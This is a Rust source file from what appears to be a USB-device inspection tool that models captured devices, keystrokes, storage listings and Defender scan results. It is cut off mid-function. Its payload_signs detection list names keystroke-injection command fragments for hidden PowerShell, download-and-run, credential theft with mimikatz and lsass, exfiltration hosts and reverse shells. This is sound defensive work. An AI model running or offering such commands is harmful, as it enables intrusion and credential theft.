//! UI-side model: devices, holds, key captures and the timeline, fed by engine events.
//! Device inspection runs on a worker thread; the UI thread never blocks on I/O.

use std::cell::RefCell;
use std::collections::{BTreeSet, VecDeque};
use std::rc::Rc;
use std::sync::Arc;
use std::sync::mpsc::{Receiver, Sender, channel};

use crate::device::{self, DeviceReport, risk::Behaviour};
use crate::engine::keymap::{self, Token};
use crate::engine::{AlertLevel, BlockReason, Event, IfaceClass, KeyEvent, Stamped, TimingRule};
use crate::win::tick_ms;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Origin {
    /// Present when the shield was armed.
    Baseline,
    /// Arrived after arming.
    New,
}

pub struct DeviceEntry {
    pub id: String,
    pub origin: Origin,
    pub present: bool,
    pub first_seen: String,
    pub surfaces: BTreeSet<IfaceClassKey>,
    pub report: Option<Arc<DeviceReport>>,
    pub inspecting: bool,
    /// Re-inspect once things settle (tick ms of last change).
    pub dirty_since: Option<u64>,
    pub keys_while_held: u32,
    pub burst: Option<(TimingRule, u32)>,
    pub held_keyboard: bool,
    pub letters: String,
    /// Clock (HH:MM) when it was unplugged; `None` while connected.
    pub gone_at: Option<String>,
    /// The keyboard shield switched the device off (it cannot type or click).
    pub switched_off: bool,
    /// Same IDs and serial as a device you trusted, other descriptors (why).
    pub identity_changed: Option<&'static str>,
    /// A live capture of this device (WinUSB in place of its real driver).
    pub capture: Option<CaptureView>,
    /// The verdict from its descriptors alone, and what the capture saw that is laid over it
    /// (in `report.risk`) right now.
    pub base_risk: Option<crate::device::risk::Risk>,
    pub seen_applied: Option<crate::device::risk::Seen>,
    /// When it left (for a device that comes back on its port as something else).
    pub gone_tick: Option<u64>,
    /// What left its port just before it came, under another ID; another device with its
    /// serial number.
    pub replug_from: Option<String>,
    pub serial_twin: Option<String>,
}

/// One USB transfer between our capture driver (WinUSB) and a quarantined device.
#[derive(Clone, Debug)]
pub struct Packet {
    pub no: u64,
    pub device: String,
    /// System-wide microseconds (performance counter): comparable across devices.
    pub t_us: u64,
    pub dir_in: bool,
    pub ep: u8,
    /// "ctrl", "intr" or "bulk".
    pub kind: &'static str,
    /// Interface class the endpoint belongs to (0 for the device's EP0 requests).
    pub class: u8,
    pub setup: Option<[u8; 8]>,
    /// Real length (data is capped at [`MAX_PACKET_DATA`]).
    pub len: u32,
    pub data: Vec<u8>,
}

/// Most data bytes kept per packet (the helper sends at most this much; a line claiming more
/// is cut here).
pub const MAX_PACKET_DATA: usize = 64 * 1024;

impl Packet {
    /// Parses the fields of a helper `PKT` line (after the kind).
    pub fn parse(no: u64, device: &str, f: &str) -> Option<Packet> {
        let mut it = f.split('\t');
        let t_us = it.next()?.parse().ok()?;
        let dir_in = it.next()? == "in";
        let ep = u8::from_str_radix(it.next()?, 16).ok()?;
        let kind = match it.next()? {
            "ctrl" => "ctrl",
            "intr" => "intr",
            "bulk" => "bulk",
            "iso" => "iso",
            _ => return None,
        };
        let class = u8::from_str_radix(it.next()?, 16).ok()?;
        let setup = match it.next()? {
            "-" => None,
            h => {
                let b = unhex(h.as_bytes());
                (b.len() == 8).then(|| [b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]])
            }
        };
        let len = it.next()?.parse().ok()?;
        let hex = it.next().unwrap_or("").as_bytes();
        let data = unhex(&hex[..hex.len().min(MAX_PACKET_DATA * 2)]);
        Some(Packet {
            no,
            device: device.to_string(),
            t_us,
            dir_in,
            ep,
            kind,
            class,
            setup,
            len,
            data,
        })
    }
}

fn unhex(b: &[u8]) -> Vec<u8> {
    (0..b.len() / 2)
        .filter_map(|i| {
            std::str::from_utf8(&b[i * 2..i * 2 + 2])
                .ok()
                .and_then(|s| u8::from_str_radix(s, 16).ok())
        })
        .collect()
}

/// A storage unit's id as people read it: "unit 2", or "unit 1:0" for interface 1, LUN 0.
pub fn unit_label(unit: u16) -> String {
    crate::gate::msc::unit_name(unit)
}

/// Characters that must never reach the screen as they are: control characters, direction
/// overrides and marks, and invisible ones.
fn hidden_char(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{200B}'..='\u{200F}'
                | '\u{061C}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2066}'..='\u{2069}'
                | '\u{FEFF}'
                | '\u{00AD}'
        )
}

/// A name or label from a device or the VM (vendor, product, volume label, threat name...):
/// `crate::win::sanitize` (control, bidi and invisible characters out, at most ~240 bytes).
fn clean_name(s: &str) -> String {
    crate::win::sanitize(s)
}

/// Free text from a device or the VM (notes, status, serial output): control, bidi and
/// invisible characters become spaces, at most `max` characters.
/// A size in a name: "64GB", "128 GB", "1TB", "2T" (decimal, as drives are sold).
fn claimed_bytes(s: &str) -> Option<u64> {
    let l = s.to_lowercase();
    let b = l.as_bytes();
    let mut best: Option<u64> = None;
    let mut i = 0;
    while i < b.len() {
        if b[i].is_ascii_digit() && (i == 0 || !b[i - 1].is_ascii_alphanumeric()) {
            let start = i;
            while i < b.len() && b[i].is_ascii_digit() {
                i += 1;
            }
            let n: u64 = l[start..i].parse().unwrap_or(0);
            let mut j = i;
            while j < b.len() && b[j] == b' ' {
                j += 1;
            }
            let unit = match (b.get(j), b.get(j + 1)) {
                (Some(b'g'), Some(b'b')) | (Some(b'g'), None) => Some(1_000_000_000u64),
                (Some(b't'), Some(b'b')) | (Some(b't'), None) => Some(1_000_000_000_000u64),
                (Some(b'g'), Some(c)) | (Some(b't'), Some(c)) if !c.is_ascii_alphanumeric() => {
                    Some(if b[j] == b'g' {
                        1_000_000_000
                    } else {
                        1_000_000_000_000
                    })
                }
                _ => None,
            };
            if let Some(u) = unit.filter(|_| (1..=100_000).contains(&n)) {
                best = best.max(Some(n.saturating_mul(u)));
            }
        } else {
            i += 1;
        }
    }
    best
}

/// Its name (USB product, SCSI product or a volume label) promises more than its disk holds.
fn fake_capacity(r: &crate::device::report::DeviceReport, c: &CaptureView) -> Option<String> {
    let real = c
        .disks
        .iter()
        .map(|d| d.blocks.saturating_mul(d.block_size.max(1) as u64))
        .max()
        .filter(|b| *b >= 1 << 20)?;
    let mut names: Vec<String> = Vec::new();
    names.extend(r.usb.as_ref().and_then(|u| u.product.clone()));
    names.extend(c.disks.iter().map(|d| d.product.clone()));
    names.extend(c.volumes.iter().map(|v| v.label.clone()));
    let (claim, name) = names
        .iter()
        .filter_map(|n| claimed_bytes(n).map(|b| (b, n)))
        .max_by_key(|(b, _)| *b)?;
    (claim as f64 > real as f64 * 1.15).then(|| {
        format!(
            "\"{name}\" promises {}, the disk holds {}",
            crate::win::human_bytes(claim),
            crate::win::human_bytes(real)
        )
    })
}

/// The USB strings and the disk's own (SCSI) strings name different brands.
fn brand_mismatch(r: &crate::device::report::DeviceReport, c: &CaptureView) -> Option<String> {
    const BRANDS: [&str; 22] = [
        "sandisk",
        "kingston",
        "samsung",
        "toshiba",
        "kioxia",
        "lexar",
        "pny",
        "transcend",
        "verbatim",
        "sony",
        "corsair",
        "adata",
        "seagate",
        "western digital",
        "crucial",
        "intenso",
        "emtec",
        "integral",
        "patriot",
        "silicon power",
        "netac",
        "lenovo",
    ];
    let brand = |s: &str| {
        let l = s.to_lowercase();
        BRANDS.iter().find(|b| l.contains(*b)).copied()
    };
    let u = r.usb.as_ref()?;
    let usb = u
        .manufacturer
        .as_deref()
        .and_then(brand)
        .or_else(|| u.product.as_deref().and_then(brand))?;
    let disk = c
        .disks
        .iter()
        .find_map(|d| brand(&d.vendor).or_else(|| brand(&d.product)))?;
    (usb != disk).then(|| format!("its USB strings say {usb}, its disk says {disk}"))
}

/// The helper's keystroke timing summary (KEYSTATS line).
#[derive(Clone, Debug, Default, PartialEq)]
pub struct KeyStats {
    pub keys: u32,
    pub hold_median_us: Option<u64>,
    pub hold_iqr_us: Option<u64>,
    pub flight_mean_us: Option<u64>,
    pub flight_cv_milli: Option<u32>,
    pub shift_together: Option<u32>,
    pub first_key_ms: Option<u32>,
}

impl KeyStats {
    fn parse(t: &str) -> Option<KeyStats> {
        let f: Vec<&str> = t.split('\t').collect();
        let n = |i: usize| f.get(i).and_then(|x| x.trim().parse::<u64>().ok());
        Some(KeyStats {
            keys: n(0)? as u32,
            hold_median_us: n(1),
            hold_iqr_us: n(2),
            flight_mean_us: n(3),
            flight_cv_milli: n(4).map(|x| x.min(u64::from(u32::MAX)) as u32),
            shift_together: n(5).map(|x| x.min(100) as u32),
            first_key_ms: n(6).map(|x| x.min(u64::from(u32::MAX)) as u32),
        })
    }

    /// Machine-regular typing: every key held the same short time, or keys a constant pace
    /// apart (even when slowed down).
    fn machine(&self) -> Option<String> {
        if self.keys < 10 {
            return None;
        }
        let held = match (self.hold_median_us, self.hold_iqr_us) {
            (Some(m), Some(iqr)) if m < 20_000 && iqr < 2_000 => Some(format!(
                "every key held about {} ms (spread {} ms)",
                m / 1000,
                iqr / 1000
            )),
            _ => None,
        };
        let paced = match self.flight_cv_milli {
            Some(cv) if cv < 100 => Some(format!(
                "keys a steady {} ms apart (varying by {}%)",
                self.flight_mean_us.unwrap_or(0) / 1000,
                cv / 10
            )),
            _ => None,
        };
        match (held, paced) {
            (Some(a), Some(b)) => Some(format!("{a}; {b}")),
            (a, b) => a.or(b),
        }
    }
}

/// Families of keystroke-injection payloads a typed line belongs to.
pub fn payload_signs(line: &str) -> Vec<&'static str> {
    let l = line.to_lowercase();
    const FAMILIES: [(&str, &[&str]); 8] = [
        (
            "hidden PowerShell",
            &[
                "-w hidden",
                "-windowstyle hidden",
                "-w h ",
                "-nop ",
                "-noni",
                "-enc ",
                "-encodedcommand",
                "-ep bypass",
                "executionpolicy bypass",
            ],
        ),
        (
            "download and run",
            &[
                "iex",
                "invoke-expression",
                "downloadstring",
                "downloadfile",
                "invoke-webrequest",
                "iwr ",
                "irm ",
                "start-bitstransfer",
                "certutil -urlcache",
                "bitsadmin /transfer",
                "mshta http",
                "regsvr32 /i:http",
                "rundll32 javascript:",
                "| sh",
                "|sh",
                "| bash",
                "|bash",
            ],
        ),
        (
            "Defender tampering",
            &[
                "set-mppreference",
                "add-mppreference",
                "disablerealtimemonitoring",
            ],
        ),
        (
            "persistence",
            &[
                "currentversion\\run",
                "schtasks /create",
                "net user /add",
                "localgroup administrators",
            ],
        ),
        (
            "credential theft",
            &[
                "key=clear",
                "cmdkey /list",
                "reg save hklm\\sam",
                "mimikatz",
                "lsass",
            ],
        ),
        (
            "exfiltration",
            &[
                "discord.com/api/webhooks",
                "pastebin.com",
                "ngrok",
                "transfer.sh",
                "webhook.site",
            ],
        ),
        (
            "covering tracks",
            &[
                "historysavepath",
                "clear-history",
                "wevtutil cl",
                "remove-item (get-psreadlineoption)",
            ],
        ),
        (
            "reverse shell",
            &["/dev/tcp/", "nc -e", "ncat -e", "net.sockets.tcpclient"],
        ),
    ];
    FAMILIES
        .iter()
        .filter(|(_, ws)| {
            ws.iter().any(|w| {
                if *w == "iex" {
                    l.split(|c: char| !c.is_ascii_alphanumeric())
                        .any(|t| t == "iex")
                } else {
                    l.contains(w)
                }
            })
        })
        .map(|(n, _)| *n)
        .collect()
}

/// The default DHCP networks of known implants.
fn implant_pool(text: &str) -> Option<&'static str> {
    const POOLS: [(&str, &str); 5] = [
        (
            "172.16.64.",
            "172.16.64.0/24, the Bash Bunny's default network",
        ),
        (
            "172.16.42.",
            "172.16.42.0/24, the WiFi Pineapple's default network",
        ),
        (
            "from 172.16.0.1",
            "an address from 172.16.0.1, P4wnP1's default",
        ),
        ("172.24.0.", "172.24.0.0/24, P4wnP1's Wi-Fi default network"),
        (
            "172.26.0.",
            "172.26.0.0/24, P4wnP1's Bluetooth default network",
        ),
    ];
    POOLS
        .iter()
        .find(|(k, _)| text.contains(k))
        .map(|(_, n)| *n)
}

pub(crate) fn clean_text(s: &str, max: usize) -> String {
    let mut out = String::with_capacity(s.len().min(max));
    for (i, c) in s.chars().enumerate() {
        if i >= max {
            out.push('…');
            break;
        }
        out.push(if hidden_char(c) { ' ' } else { c });
    }
    out
}

/// The unit a reader note names: "unit 3: ..." is 3, "unit 1:0: ..." interface 1, LUN 0
/// (as `gate::msc::unit_name` writes them). `None` when it names none.
fn unit_of_note(t: &str) -> Option<u16> {
    let rest = t.strip_prefix("unit ")?;
    let digits = |s: &str| -> Option<(u16, usize)> {
        let n = s.bytes().take_while(u8::is_ascii_digit).count();
        (n > 0 && n <= 5).then(|| s[..n].parse().ok().map(|v| (v, n)))?
    };
    let (a, n) = digits(rest)?;
    let after = &rest[n..];
    if let Some(lun) = after.strip_prefix(':').and_then(digits) {
        // "1:0" followed by the end of the name.
        let tail = &after[1 + lun.1..];
        if (tail.is_empty() || tail.starts_with([':', ' '])) && a <= 255 && lun.0 <= 255 {
            return Some((a << 8) | lun.0);
        }
    }
    (after.is_empty() || after.starts_with([':', ' '])).then_some(a)
}

/// Caps on what one capture keeps (the helper and the VM are not trusted to be brief).
/// Packets kept, and their data bytes (the oldest go first).
const MAX_PACKETS: usize = 2_000_000;
const MAX_PACKET_BYTES: usize = 2 << 30;
const MAX_DISKS: usize = 256;
const MAX_VOLUMES: usize = 1024;
const MAX_GAPS: usize = 4096;
const MAX_VMETA: usize = 1024;
const MAX_FILES: usize = 2_000_000;
/// Path bytes kept over all files.
const MAX_FILE_BYTES: usize = 512 << 20;
/// Longest path kept (longer ones are counted as not kept).
const MAX_PATH_BYTES: usize = 8192;
const MAX_FLAGS: usize = 32;
const MAX_DISK_NOTES: usize = 10_000;
const MAX_NOTE_CHARS: usize = 1000;
const MAX_STATUS_CHARS: usize = 400;
const MAX_ACTIVITY: usize = 10_000;
const MAX_NET_LINES: usize = 200_000;
const MAX_NET_CHARS: usize = 600;
const MAX_NET_FLAGS: usize = 1024;
const MAX_SERIAL_BYTES: usize = 64 << 20;
const MAX_TYPED_BYTES: usize = 16 << 20;
const MAX_AV: usize = 1_000_000;
const MAX_AV_OK: usize = 2_000_000;
const MAX_AV_UNITS: usize = 1024;
/// Network signals the verdict looks at: always kept, however many others came first.
const VERDICT_NET_FLAGS: [&str; 7] = [
    "route-hijack",
    "wpad",
    "rogue-ra",
    "dhcp-offer",
    "default-route",
    "dns-server",
    "routes",
];

/// What a capture has seen so far. Kept in memory only.
#[derive(Clone, Default)]
pub struct CaptureView {
    pub live: bool,
    pub status: String,
    /// What it typed: characters as typed, special keys and shortcuts as `[WIN+R]`.
    pub typed: String,
    pub keys: u32,
    /// Other activity (mouse, raw reports, steps), newest last, capped.
    pub notes: Vec<String>,
    pub failed: bool,
    /// Storage read through the capture driver (read-only SCSI, nothing mounted).
    pub disks: Vec<CapDisk>,
    pub volumes: Vec<CapVolume>,
    /// Shared so the UI can hold a copy of the view each frame without copying the list.
    pub files: std::sync::Arc<Vec<CapFile>>,
    /// Space outside any file system, with whether data was found there.
    pub gaps: Vec<CapGap>,
    /// Files past the cap, not kept.
    pub files_dropped: u32,
    /// Path bytes of the files kept.
    files_bytes: usize,
    pub disk_notes: Vec<String>,
    /// Notes past the cap, not kept (the incomplete flag never depends on them).
    pub notes_dropped: u32,
    /// Units, volumes, gaps or partition details past the caps, not kept: the listing can't be
    /// called complete.
    pub not_kept: u32,
    /// Lines the app could not take (too long, or the helper's queue overflowed): the listing
    /// can't be called complete.
    pub lines_dropped: u64,
    /// Packets the app could not keep up with (not in the packet view).
    pub pkts_dropped: u64,
    /// What a fake network adapter sent: "proto  summary  [flags]", newest last, capped.
    pub net: Vec<String>,
    /// Attack signals seen in its network traffic (dhcp-offer, route-hijack, ...).
    pub net_flags: std::collections::BTreeSet<String>,
    /// What a serial port printed.
    pub serial: String,
    /// A Defender scan of its files was asked for.
    pub av_requested: bool,
    /// Microsoft Defender's detections: (unit, volume, path on the stick, threat).
    pub av: Vec<(u16, usize, String, String)>,
    /// Detections past the cap, not kept, or not readable: while any, no unit is called clean.
    pub av_dropped: u32,
    /// Every detection line per unit, kept or not (the list above is capped).
    pub av_hits: std::collections::BTreeMap<u16, u32>,
    /// Files Defender scanned whole and found nothing in: (unit, volume, path). Anything not
    /// here and not in `av` was not scanned (cut, skipped, deleted, or no scan ran).
    pub av_ok: std::collections::HashSet<(u16, usize, String)>,
    /// Each unit's AVDONE.
    pub av_done: std::collections::BTreeMap<u16, AvDone>,
    /// Units the reader did not hand to Defender, and why (AVSKIP).
    pub av_skip: std::collections::BTreeMap<u16, String>,
    /// The reader said its listing was cut short (an INCOMPLETE line, or a note marked
    /// "incomplete: "). A flag, so no cap on stored notes can lose it.
    pub incomplete: bool,
    /// What it typed may be missing keys (an undecodable report, a suspicious rollover, a
    /// reader that stopped): said in its own words, apart from the storage listing.
    pub keys_incomplete: Option<String>,
    /// The units those lines named ("unit N: ..."), so one unit's gap does not cast doubt on
    /// another's.
    pub incomplete_units: BTreeSet<u16>,
    /// Something was incomplete that no unit can be named for: every unit is in doubt.
    pub incomplete_unattributed: bool,
    /// Units the helper offered for formatting: unit -> (one-time code, blocks, block size).
    pub format_offers: std::collections::BTreeMap<u16, (String, u64, u32)>,
    /// How a format ended, per unit.
    pub format_results: std::collections::BTreeMap<u16, FormatResult>,
    /// The Files tab's content preview of one file (read through the capture, nothing mounted).
    pub preview: Option<Preview>,
    /// Every detection in `av`, to tell a repeat (a file scanned again) at once.
    pub av_seen: std::collections::HashSet<(u16, usize, String, String)>,
    /// Characters it typed as Alt+numpad codes, and the launch shortcuts it pressed.
    pub alt_codes: u32,
    pub launchers: BTreeSet<String>,
    /// Files flagged like a USB worm's, or flagged at all (kept as FILE lines arrive).
    pub worm_files: bool,
    pub odd_files: bool,
    pub shortcut_files: bool,
    pub hidden_dirs: bool,
    /// The line being typed (plain characters), and what typed lines matched.
    pub line: String,
    pub payload: BTreeSet<&'static str>,
    /// A known implant's DHCP network it handed out.
    pub implant_net: Option<&'static str>,
    /// What the helper's active probes found: (topic, result, detail), bounded.
    pub probes: Vec<(String, String, String)>,
    /// The latest keystroke timing summary.
    pub keystats: Option<KeyStats>,
    /// Units whose whole-stick Defender scan was asked for and has not answered yet.
    pub av_units_pending: std::collections::BTreeSet<u16>,
    /// Files sent to Defender by hand, not answered yet.
    pub av_pending: std::collections::BTreeSet<(u16, usize, String)>,
    /// Hand-picked scans done, per unit: (files scanned, detections, Defender ran).
    pub av_sel: std::collections::BTreeMap<u16, (usize, usize, bool)>,
}

/// The first bytes of one file, as the helper read them.
#[derive(Clone, Debug, Default)]
pub struct Preview {
    /// The request's id: only its own content lines fill it.
    pub id: String,
    pub unit: u16,
    pub volume: usize,
    pub path: String,
    /// The deleted entry of that path.
    pub deleted: bool,
    /// Where and how its file system keeps it (FILEINFO lines): label, value.
    pub ondisk: Vec<(String, String)>,
    pub bytes: Vec<u8>,
    /// The file's size as listed.
    pub size: u64,
    pub done: bool,
    /// "ok" or why there is nothing to show.
    pub status: String,
}

/// A FORMATDONE line.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct FormatResult {
    /// verified, unverified, interrupted, nothing written, refused
    pub outcome: String,
    pub verified: bool,
    pub bytes: u64,
    pub notes: Vec<String>,
}

/// What Defender's scan of one unit came to (an AVDONE line).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct AvDone {
    /// Files whose copy was started.
    pub copied: u32,
    pub hits: u32,
    /// Every listed file was copied whole.
    pub complete: bool,
    /// Defender really scanned (false for a line without the field).
    pub ran: bool,
    pub listed: u32,
    pub whole: u32,
    pub not_copied: u32,
    /// Why the scan did not run.
    pub why: String,
}

impl AvDone {
    fn parse(t: &str) -> Option<(u16, AvDone)> {
        let f: Vec<&str> = t.split('\t').collect();
        let n = |i: usize| f.get(i).and_then(|v| v.parse().ok()).unwrap_or(0);
        Some((
            f.first()?.parse().ok()?,
            AvDone {
                copied: n(1),
                hits: n(2),
                complete: f.get(3) == Some(&"complete"),
                ran: f.get(4) == Some(&"true"),
                listed: n(5),
                whole: n(6),
                not_copied: n(7),
                why: f
                    .get(8)
                    .map(|s| clean_text(s, MAX_STATUS_CHARS))
                    .unwrap_or_default(),
            },
        ))
    }
}

/// What can be said about Defender and one unit.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum AvVerdict {
    /// This many detections on the unit (whatever else happened).
    Found(usize),
    /// Defender did not scan the unit, for this reason.
    NotScanned(String),
    /// Scanned, and every listed file on the unit was scanned whole: nothing found.
    Clean(usize),
    /// Scanned, nothing found in `ok` files, but `unscanned` listed files were not scanned
    /// whole (0 when the count is unknown but not everything was scanned).
    Partly { ok: usize, unscanned: usize },
}

impl AvVerdict {
    /// One line about `unit`. Never "nothing found" unless every listed file was scanned.
    pub fn text(&self, unit: u16) -> String {
        let u = unit_label(unit);
        match self {
            AvVerdict::Found(n) => format!("Microsoft Defender: {n} detection(s) on {u}"),
            AvVerdict::NotScanned(why) => format!("Defender did not scan {u} ({why})"),
            AvVerdict::Clean(n) => {
                format!("Microsoft Defender: {u}, {n} file(s) scanned, nothing found")
            }
            AvVerdict::Partly { ok, unscanned: 0 } => format!(
                "Microsoft Defender: {u}, nothing found in the {ok} file(s) scanned, but not every file was scanned"
            ),
            AvVerdict::Partly { ok, unscanned } => format!(
                "Microsoft Defender: {u}, nothing found in {ok} file(s); {unscanned} not scanned"
            ),
        }
    }
}

#[derive(Clone, Debug, Default)]
pub struct CapDisk {
    /// `(interface << 8) | LUN` (see [`unit_label`]).
    pub unit: u16,
    pub vendor: String,
    pub product: String,
    pub revision: String,
    pub blocks: u64,
    pub block_size: u32,
    pub device_type: u8,
    pub removable: bool,
    /// Why it could not be read ("" = read).
    pub error: String,
}

#[derive(Clone, Debug, Default)]
pub struct CapVolume {
    pub unit: u16,
    pub index: usize,
    pub scheme: String,
    pub part_type: String,
    pub fs: String,
    pub start: u64,
    pub sectors: u64,
    pub label: String,
    /// A partition Windows hides or gives no letter (hidden type, GPT attributes, EFI...).
    pub hidden: bool,
    pub part_name: String,
    /// What the partition table and the file system say about it, in order.
    pub meta: Vec<(String, String)>,
}

/// Space outside any file system: unallocated, before or after the partitions, or the slack
/// between a file system's end and its partition's end. `nonzero`: data was found there.
#[derive(Clone, Debug, Default)]
pub struct CapGap {
    pub unit: u16,
    pub start: u64,
    pub sectors: u64,
    pub kind: String,
    pub nonzero: bool,
    pub sampled: u64,
}

#[derive(Clone, Debug, Default)]
pub struct CapFile {
    pub unit: u16,
    pub volume: usize,
    /// As the stick stores it (the identity Defender's lines refer to); draw it through
    /// `inspector::shown_path`.
    pub path: String,
    pub dir: bool,
    pub size: u64,
    pub hidden: bool,
    pub system: bool,
    pub modified: String,
    pub flags: Vec<String>,
    pub created: String,
    pub accessed: String,
    /// Attribute letters as the file system stores them (R H S A D C E T O P L).
    pub attrs: String,
    /// A deleted entry still on the stick.
    pub deleted: bool,
}

impl CaptureView {
    /// Drops what was listed for one unit (after a format the helper lists it again).
    pub fn forget_unit(&mut self, unit: u16) {
        self.disks.retain(|d| d.unit != unit);
        self.volumes.retain(|v| v.unit != unit);
        self.gaps.retain(|g| g.unit != unit);
        std::sync::Arc::make_mut(&mut self.files).retain(|f| f.unit != unit);
        self.av.retain(|a| a.0 != unit);
        self.av_hits.remove(&unit);
        self.av_ok.retain(|a| a.0 != unit);
        self.av_done.remove(&unit);
        self.av_skip.remove(&unit);
        self.incomplete_units.remove(&unit);
    }

    /// The first probe line of this topic and result, as its detail.
    fn probe(&self, topic: &str, result: &str) -> Option<String> {
        self.probes
            .iter()
            .find(|(t, r, _)| t == topic && r == result)
            .map(|(.., d)| d.clone())
    }

    /// What it typed is a YubiKey one-time code or barcode scans: machine-made typing by design.
    fn typed_is_scanner(&self) -> bool {
        let lines: Vec<&str> = self.typed.lines().filter(|l| !l.is_empty()).collect();
        !lines.is_empty()
            && lines.iter().all(|l| {
                let l = l.trim_end_matches("[ENTER]").trim_end_matches("[TAB]");
                let otp = (32..=48).contains(&l.len())
                    && l.chars().all(|c| "cbdefghijklnrtuv".contains(c));
                let code = (4..=48).contains(&l.len())
                    && l.chars()
                        .all(|c| c.is_ascii_digit() || c.is_ascii_uppercase() || c == '-');
                otp || code
            })
    }

    /// What it was seen doing, for the verdict.
    pub fn seen(&self) -> crate::device::risk::Seen {
        let mut payload: BTreeSet<&'static str> = self.payload.clone();
        payload.extend(payload_signs(&self.line));
        let has = |f: &str| self.net_flags.contains(f);
        let shortcut_over_hidden = self.shortcut_files && self.hidden_dirs;
        crate::device::risk::Seen {
            keys: self.keys,
            alt_codes: self.alt_codes,
            launchers: self.launchers.iter().cloned().collect(),
            keys_incomplete: self.keys_incomplete.is_some(),
            // However they were counted: kept, dropped past the cap, or only in a summary.
            defender_hits: (self.av.len() + self.av_dropped as usize)
                .max(self.av_hits.values().map(|n| *n as usize).sum())
                .max(self.av_done.values().map(|d| d.hits as usize).sum()),
            worm_files: self.worm_files || (self.odd_files && shortcut_over_hidden),
            odd_files: self.odd_files || self.gaps.iter().any(|g| g.nonzero),
            listing_incomplete: self.listing_incomplete(),
            net_hijack: has("route-hijack") || has("wpad") || has("rogue-ra"),
            net_services: has("dhcp-offer")
                || has("default-route")
                || has("dns-server")
                || has("routes"),
            // A partition that runs past the end of its disk.
            past_end: self.volumes.iter().any(|v| {
                self.disks.iter().any(|d| {
                    d.unit == v.unit && d.blocks > 0 && v.start.saturating_add(v.sectors) > d.blocks
                })
            }),
            payload: payload.into_iter().map(str::to_string).collect(),
            desc_changed: self.probe("desc", "changed"),
            hidden_strings: self
                .probes
                .iter()
                .filter(|(t, r, _)| t == "strings" && r == "hidden")
                // Microsoft's OS string (index 0xEE, "MSFT100…") is no secret: it has its own line.
                .filter(|(.., d)| !(d.starts_with("index 0xEE") && d.contains("\"MSFT1")))
                .map(|(.., d)| d.clone())
                .collect(),
            langs: self.probe("langs", "differ"),
            led_reacted: self.probe("led", "reacted"),
            locks_probed: self.probe("locks", "probed"),
            read_twice: self.probe("twice", "changed"),
            name_poisoning: self
                .probe("net", "llmnr-answer")
                .or_else(|| self.probe("net", "nbns-answer")),
            wildcard_dns: self.probe("net", "wildcard-dns"),
            open_ports: self.probe("net", "open-ports"),
            host_scan: self.probe("net", "scan"),
            machine_rhythm: self
                .keystats
                .as_ref()
                .filter(|_| !self.typed_is_scanner())
                .and_then(KeyStats::machine),
            shift_together: self
                .keystats
                .as_ref()
                .filter(|k| k.keys >= 20 && !self.typed_is_scanner())
                .and_then(|k| k.shift_together),
            first_key_ms: self
                .keystats
                .as_ref()
                .filter(|_| !self.typed_is_scanner())
                .and_then(|k| k.first_key_ms),
            implant_net: self.implant_net.map(str::to_string),
            gadget_disk: self.disks.iter().any(|d| {
                d.vendor.trim().eq_ignore_ascii_case("linux")
                    && (d.product.contains("File-Stor Gadget")
                        || d.product.contains("File-CD Gadget"))
            }),
            ..Default::default()
        }
    }

    /// An empty view for a capture that was asked to have Defender scan what it reads.
    pub fn with_defender_scan() -> CaptureView {
        CaptureView {
            av_requested: true,
            ..Default::default()
        }
    }

    /// The stick's listing is incomplete: a limit, budget, loop or read error cut it short
    /// (the parser prefixes those notes with "incomplete: "), files or other parts of it were
    /// not kept, lines were lost, or a unit could not be read at all. Whatever was not listed
    /// can't be called clean.
    pub fn listing_incomplete(&self) -> bool {
        self.incomplete
            || self.files_dropped > 0
            || self.not_kept > 0
            || self.lines_dropped > 0
            || self.disks.iter().any(|d| !d.error.is_empty())
    }

    /// Whether anything about Defender should be said at all.
    pub fn av_asked(&self) -> bool {
        self.av_requested
            || !self.av_done.is_empty()
            || !self.av_skip.is_empty()
            || !self.av.is_empty()
    }

    /// Defender's result for every unit the capture saw (none when no scan was asked for).
    pub fn av_units(&self) -> Vec<(u16, AvVerdict)> {
        if !self.av_asked() {
            return Vec::new();
        }
        let mut units: BTreeSet<u16> = self.disks.iter().map(|d| d.unit).collect();
        units.extend(self.av_done.keys().copied());
        units.extend(self.av_skip.keys().copied());
        units.extend(self.av.iter().map(|a| a.0));
        units.extend(self.av_hits.keys().copied());
        units.extend(self.files.iter().map(|f| f.unit));
        units.into_iter().map(|u| (u, self.av_verdict(u))).collect()
    }

    /// Defender's result for one unit.
    pub fn av_verdict(&self, unit: u16) -> AvVerdict {
        // The detection list is capped: count from the uncapped counter and from AVDONE.
        let hits = (self.av_hits.get(&unit).copied().unwrap_or(0) as usize)
            .max(self.av.iter().filter(|a| a.0 == unit).count())
            .max(self.av_done.get(&unit).map_or(0, |d| d.hits as usize));
        if hits > 0 {
            return AvVerdict::Found(hits);
        }
        let Some(done) = self.av_done.get(&unit) else {
            return AvVerdict::NotScanned(match self.av_skip.get(&unit) {
                Some(why) => why.clone(),
                None if self.live => "not finished yet".into(),
                None => "no result came back".into(),
            });
        };
        if !done.ran {
            return AvVerdict::NotScanned(if done.why.is_empty() {
                "the scan did not run".into()
            } else {
                done.why.clone()
            });
        }
        let mut ok = 0usize;
        let mut unscanned = 0usize;
        for f in self
            .files
            .iter()
            .filter(|f| f.unit == unit && !f.dir && !f.deleted)
        {
            if self.av_ok.contains(&(f.unit, f.volume, f.path.clone())) {
                ok += 1;
            } else {
                unscanned += 1;
            }
        }
        // Clean only for a listing that is whole: a file never listed was never checked here.
        if unscanned == 0
            && done.complete
            && done.not_copied == 0
            && self.av_dropped == 0
            && self.unit_listing_complete(unit)
        {
            AvVerdict::Clean(ok)
        } else {
            AvVerdict::Partly {
                ok,
                unscanned: unscanned.max(done.not_copied as usize),
            }
        }
    }

    /// Folds one helper line (kind, then its tab-separated fields) into the view. Every string
    /// that will be drawn is cleaned here, and every list is capped; whatever a cap drops that
    /// the listing depends on marks it incomplete.
    pub fn apply_line(&mut self, kind: &str, text: &str) {
        match kind {
            "KEY" => {
                self.keys += 1;
                // Alt+numpad digits spell characters by code; these shortcuts launch things.
                if text.starts_with("ALT+KP_") {
                    self.alt_codes += 1;
                }
                const LAUNCH: [&str; 7] = [
                    "WIN+R",
                    "WIN+X",
